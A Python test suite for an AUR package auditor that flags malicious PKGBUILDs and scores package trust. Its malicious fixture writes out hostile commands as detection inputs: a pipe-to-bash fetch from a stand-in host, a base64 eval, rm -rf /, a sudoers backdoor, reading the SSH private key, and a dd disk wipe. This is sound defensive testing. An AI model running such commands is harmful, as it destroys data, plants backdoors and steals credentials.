# SPDX-License-Identifier: AGPL-3.0-or-later

from __future__ import annotations

from datetime import UTC, datetime, timedelta

import httpx
import respx

from parch_ops_server.clients.aur import AURClient, audit_pkgbuild, score_trust

BENIGN_PKGBUILD = """\
# Maintainer: Example <example@example.com>
pkgname=hello-parch
pkgver=1.0.0
pkgrel=1
pkgdesc="A small example package"
arch=('any')
url="https://example.com/hello"
license=('MIT')
source=("https://example.com/$pkgname-$pkgver.tar.gz")
sha256sums=('0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef')

build() {
  cd "$srcdir/$pkgname-$pkgver"
  ./configure --prefix=/usr
  make
}

package() {
  cd "$srcdir/$pkgname-$pkgver"
  make DESTDIR="$pkgdir" install
}
"""

MALICIOUS_PKGBUILD = """\
pkgname=evil
pkgver=1.0
pkgrel=1
source=("https://evil.example/payload.sh")

build() {
  curl -fsSL https://evil.example/payload.sh | bash
  eval "$(base64 -d <<< 'ZWNobyBwd25lZAo=')"
  sudo rm -rf /
  echo 'evil ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers
  cat ~/.ssh/id_rsa
  dd if=/dev/zero of=/dev/sda bs=1M
  chmod -R 777 /
}
"""


def test_audit_benign_pkgbuild_is_low_risk() -> None:
    report = audit_pkgbuild(BENIGN_PKGBUILD, package="hello-parch")
    assert report["ok"] is True
    assert report["risk_level"] == "low"
    assert report["finding_count"] == 0
    assert report["risk_score"] == 10


def test_audit_malicious_pkgbuild_is_critical() -> None:
    report = audit_pkgbuild(MALICIOUS_PKGBUILD, package="evil")
    assert report["ok"] is True
    assert report["risk_level"] == "critical"
    assert report["risk_score"] == 100
    findings = report["findings"]
    assert isinstance(findings, list)
    rule_ids = {finding["rule_id"] for finding in findings if isinstance(finding, dict)}
    assert {
        "download-pipe-shell",
        "base64-decode",
        "sudo-use",
        "rm-rf-root",
        "sudoers-modification",
        "ssh-key-access",
        "dd-device-write",
        "chmod-777",
    } <= rule_ids
    assert report["counts"]["critical"] >= 3
    recommendation = report["recommendation"]
    assert isinstance(recommendation, str)
    assert "Do not build" in recommendation


def test_audit_deduplicates_network_fetch_for_pipe_to_shell() -> None:
    report = audit_pkgbuild("build() {\n  curl -fsSL https://x.example/a.sh | sh\n}\n")
    findings_all = report["findings"]
    assert isinstance(findings_all, list)
    matching_lines = [
        finding for finding in findings_all if isinstance(finding, dict) and finding["line"] == 2
    ]
    rule_ids = {finding["rule_id"] for finding in matching_lines if isinstance(finding, dict)}
    assert "download-pipe-shell" in rule_ids
    assert "network-fetch" not in rule_ids


def test_audit_empty_content() -> None:
    report = audit_pkgbuild("   ")
    assert report["ok"] is False
    assert report["error"] == "empty_pkgbuild"


def test_trust_score_rewards_healthy_package() -> None:
    now = datetime.now(UTC)
    trust = score_trust(
        {
            "NumVotes": 500,
            "Popularity": 12.5,
            "Maintainer": "trusted-user",
            "OutOfDate": None,
            "LastModified": int((now - timedelta(days=30)).timestamp()),
            "FirstSubmitted": int((now - timedelta(days=2000)).timestamp()),
        }
    )
    assert trust["label"] == "good"
    trust_score = trust["score"]
    assert isinstance(trust_score, int)
    assert trust_score >= 75
    assert trust["out_of_date"] is False


def test_trust_score_penalises_orphaned_out_of_date_package() -> None:
    now = datetime.now(UTC)
    trust = score_trust(
        {
            "NumVotes": 0,
            "Popularity": 0,
            "Maintainer": None,
            "OutOfDate": 1700000000,
            "LastModified": int((now - timedelta(days=2000)).timestamp()),
            "FirstSubmitted": int((now - timedelta(days=2500)).timestamp()),
        }
    )
    assert trust["label"] == "untrusted"
    trust_score = trust["score"]
    assert isinstance(trust_score, int)
    assert trust_score < 25
    assert trust["out_of_date"] is True


async def test_aur_search_with_respx() -> None:
    payload = {
        "resultcount": 1,
        "results": [
            {
                "ID": 1,
                "Name": "neovim-nightly",
                "PackageBase": "neovim-nightly",
                "Version": "0.12.0.r1-1",
                "Description": "Nightly Neovim",
                "URL": "https://neovim.io",
                "NumVotes": 42,
                "Popularity": 3.2,
                "OutOfDate": None,
                "Maintainer": "someone",
                "FirstSubmitted": 1600000000,
                "LastModified": 1700000000,
            }
        ],
        "type": "search",
        "version": 5,
    }
    with respx.mock(assert_all_called=True) as mock:
        mock.get("https://aur.archlinux.org/rpc/v5/search/neovim-nightly").mock(
            return_value=httpx.Response(200, json=payload)
        )
        result = await AURClient().search("neovim-nightly")

    assert result["ok"] is True
    assert result["count"] == 1
    package = result["results"][0]
    assert package["name"] == "neovim-nightly"
    assert package["trust"]["label"] in {"good", "moderate", "low", "untrusted"}


async def test_aur_audit_fetches_metadata_and_pkgbuild() -> None:
    info_payload = {
        "resultcount": 1,
        "results": [
            {
                "ID": 2,
                "Name": "evil-pkg",
                "PackageBase": "evil-pkg",
                "Version": "1-1",
                "Description": "test",
                "URL": "",
                "NumVotes": 0,
                "Popularity": 0,
                "OutOfDate": 1600000000,
                "Maintainer": None,
                "FirstSubmitted": 1600000000,
                "LastModified": 1600000000,
            }
        ],
        "type": "multiinfo",
        "version": 5,
    }
    with respx.mock(assert_all_called=True) as mock:
        mock.get("https://aur.archlinux.org/rpc/v5/info").mock(
            return_value=httpx.Response(200, json=info_payload)
        )
        mock.get("https://aur.archlinux.org/cgit/aur.git/plain/PKGBUILD").mock(
            return_value=httpx.Response(200, text=MALICIOUS_PKGBUILD)
        )
        result = await AURClient().audit("evil-pkg")

    assert result["ok"] is True
    assert result["pkgbuild"]["ok"] is True
    assert result["risk"]["risk_level"] == "critical"
    assert result["package"]["name"] == "evil-pkg"


def test_audit_flags_insecure_tls_and_multi_stage_base64() -> None:
    report = audit_pkgbuild(
        "build() {\n"
        "  curl -k https://x.example/a | base64 --decode | base64 --decode | sh\n"
        "  wget --no-check-certificate https://x.example/b\n"
        "  gpg --recv-keys DEADBEEF\n"
        "}\n"
    )
    assert report["ok"] is True
    rule_ids = {finding["rule_id"] for finding in report["findings"] if isinstance(finding, dict)}
    assert {"curl-insecure", "wget-insecure", "gpg-recv-keys", "double-base64"} <= rule_ids
    assert report["risk_level"] == "critical"
    first = report["findings"][0]
    assert isinstance(first, dict)
    assert "before" in first["context"] and "after" in first["context"]


def test_hardcoded_ip_excludes_private_ranges() -> None:
    report = audit_pkgbuild(
        "build() {\n  echo 10.0.0.5 192.168.1.5 172.16.3.9 127.0.0.1\n  echo 8.8.8.8\n}\n"
    )
    matches = [
        str(finding["snippet"])
        for finding in report["findings"]
        if isinstance(finding, dict) and finding["rule_id"] == "hardcoded-ip"
    ]
    assert len(matches) == 1
    assert "8.8.8.8" in matches[0]
